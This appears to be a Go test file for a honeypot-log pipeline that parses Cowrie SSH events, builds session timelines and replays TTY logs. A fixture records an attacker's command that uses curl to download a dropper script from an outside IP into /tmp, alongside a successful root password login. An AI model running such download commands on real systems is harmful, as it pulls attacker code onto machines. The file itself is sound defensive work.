package pipeline

import (
	"bytes"
	"context"
	"strings"
	"testing"
	"time"
)

func TestTTYLogRoundTripAndTranscript(t *testing.T) {
	t0 := time.Date(2026, 12, 26, 18, 0, 0, 123000, time.UTC)
	frames := []TTYFrame{
		{Op: TTYOpOpen, TTY: 0, Dir: TTYDirOutput, Timestamp: t0},
		{Op: TTYOpWrite, TTY: 0, Dir: TTYDirOutput, Timestamp: t0.Add(10 * time.Millisecond), Data: []byte("root@sensor:~# ")},
		{Op: TTYOpWrite, TTY: 0, Dir: TTYDirInput, Timestamp: t0.Add(20 * time.Millisecond), Data: []byte("uname -a\n")},
		{Op: TTYOpWrite, TTY: 0, Dir: TTYDirOutput, Timestamp: t0.Add(30 * time.Millisecond), Data: []byte("Linux sensor 6.8.0 aarch64\n")},
		{Op: TTYOpClose, TTY: 0, Dir: TTYDirOutput, Timestamp: t0.Add(40 * time.Millisecond)},
	}

	var buf bytes.Buffer
	if err := WriteTTYLog(&buf, frames); err != nil {
		t.Fatalf("WriteTTYLog: %v", err)
	}

	got, err := ParseTTYLog(&buf)
	if err != nil {
		t.Fatalf("ParseTTYLog: %v", err)
	}
	if len(got) != len(frames) {
		t.Fatalf("got %d frames, want %d", len(got), len(frames))
	}
	for i := range frames {
		if got[i].Op != frames[i].Op || got[i].Dir != frames[i].Dir || !bytes.Equal(got[i].Data, frames[i].Data) {
			t.Errorf("frame %d mismatch: got %+v, want %+v", i, got[i], frames[i])
		}
		if !got[i].Timestamp.Equal(frames[i].Timestamp) {
			t.Errorf("frame %d timestamp = %v, want %v", i, got[i].Timestamp, frames[i].Timestamp)
		}
	}

	transcript := BuildTranscript(got)
	if !strings.Contains(transcript, "uname -a\n") || !strings.Contains(transcript, "Linux sensor 6.8.0") {
		t.Errorf("unexpected transcript: %q", transcript)
	}
}

func TestCowrieReplayTimelineAndSessionizer(t *testing.T) {
	jsonl := strings.Join([]string{
		`{"eventid":"cowrie.session.connect","session":"sess-1","timestamp":"2026-12-26T18:00:00.000000Z","sensor":"eu-fsn1","src_ip":"198.51.100.10","src_port":51234,"dst_port":22,"protocol":"ssh"}`,
		`{"eventid":"cowrie.login.failed","session":"sess-1","timestamp":"2026-12-26T18:00:01.000000Z","username":"root","password":"wrong"}`,
		`{"eventid":"cowrie.login.success","session":"sess-1","timestamp":"2026-12-26T18:00:02.000000Z","username":"root","password":"password123"}`,
		`{"eventid":"cowrie.command.input","session":"sess-1","timestamp":"2026-12-26T18:00:03.000000Z","input":"uname -a; curl -fsSL http://203.0.113.55/drop.sh -o /tmp/d.sh"}`,
		`{"eventid":"cowrie.session.file_download","session":"sess-1","timestamp":"2026-12-26T18:00:04.000000Z","url":"http://203.0.113.55/drop.sh","outfile":"/tmp/d.sh","shasum":"aabbccdd"}`,
		`{"eventid":"cowrie.log.closed","session":"sess-1","timestamp":"2026-12-26T18:00:05.000000Z","ttylog":"tty/sess-1.log"}`,
		`{"eventid":"cowrie.session.closed","session":"sess-1","timestamp":"2026-12-26T18:00:06.000000Z","duration":6.0,"message":"Connection lost after 6 seconds"}`,
	}, "\n")

	q := NewMemoryJobQueue(8)
	sz, err := NewSessionizer(q, SessionizerConfig{EmitOnPayload: true})
	if err != nil {
		t.Fatalf("NewSessionizer: %v", err)
	}

	jobs, err := sz.IngestJSONL(context.Background(), strings.NewReader(jsonl))
	if err != nil {
		t.Fatalf("IngestJSONL: %v", err)
	}
	if len(jobs) != 2 {
		t.Fatalf("expected 2 jobs (payload_arrived + session_closed), got %d", len(jobs))
	}
	if jobs[0].Trigger != TriggerPayloadArrived {
		t.Errorf("first trigger = %s, want %s", jobs[0].Trigger, TriggerPayloadArrived)
	}
	if jobs[1].Trigger != TriggerSessionClosed {
		t.Errorf("second trigger = %s, want %s", jobs[1].Trigger, TriggerSessionClosed)
	}
	if jobs[1].TTYLogPath != "tty/sess-1.log" {
		t.Errorf("TTYLogPath = %q, want tty/sess-1.log", jobs[1].TTYLogPath)
	}
	if sz.ActiveSessions() != 0 {
		t.Errorf("expected 0 active sessions after close, got %d", sz.ActiveSessions())
	}

	ttyFrames := []TTYFrame{
		{Op: TTYOpWrite, Dir: TTYDirInput, Timestamp: time.Date(2026, 12, 26, 18, 0, 3, 500000000, time.UTC), Data: []byte("uname -a\n")},
	}
	tl, err := (CowrieReplayer{}).BuildTimeline(jobs[1].Events, ttyFrames)
	if err != nil {
		t.Fatalf("BuildTimeline: %v", err)
	}
	if tl.SessionID != "sess-1" || tl.SensorID != "eu-fsn1" || tl.SrcIP != "198.51.100.10" {
		t.Errorf("unexpected timeline header: %+v", tl)
	}
	if len(tl.Credentials) != 2 || tl.Credentials[0].Success || !tl.Credentials[1].Success {
		t.Errorf("unexpected credentials: %+v", tl.Credentials)
	}
	if len(tl.Commands) != 1 || len(tl.DroppedFiles) != 1 || len(tl.URLs) != 1 {
		t.Errorf("unexpected commands/files/urls: cmds=%d files=%d urls=%d", len(tl.Commands), len(tl.DroppedFiles), len(tl.URLs))
	}
	for i := 1; i < len(tl.Events); i++ {
		if tl.Events[i].Timestamp.Before(tl.Events[i-1].Timestamp) {
			t.Fatalf("timeline events out of order at index %d", i)
		}
		if tl.Events[i].Sequence != i+1 {
			t.Fatalf("unexpected sequence %d at index %d", tl.Events[i].Sequence, i)
		}
	}
}

func TestSessionizerFlushIdle(t *testing.T) {
	q := NewMemoryJobQueue(4)
	sz, err := NewSessionizer(q, SessionizerConfig{})
	if err != nil {
		t.Fatal(err)
	}
	t0 := time.Date(2026, 12, 26, 18, 0, 0, 0, time.UTC)
	_, err = sz.IngestEvent(context.Background(), CowrieEvent{
		EventID:   EventSessionConnect,
		Session:   "open-sess",
		Timestamp: t0,
		Sensor:    "us-ash",
	})
	if err != nil {
		t.Fatal(err)
	}
	if sz.ActiveSessions() != 1 {
		t.Fatalf("expected 1 active session, got %d", sz.ActiveSessions())
	}

	flushed, err := sz.FlushIdle(context.Background(), t0.Add(10*time.Minute), 5*time.Minute)
	if err != nil {
		t.Fatal(err)
	}
	if len(flushed) != 1 || flushed[0].Trigger != TriggerIdleTimeout {
		t.Fatalf("expected 1 idle timeout job, got %+v", flushed)
	}
	if sz.ActiveSessions() != 0 {
		t.Fatalf("expected 0 active sessions after flush, got %d", sz.ActiveSessions())
	}
}
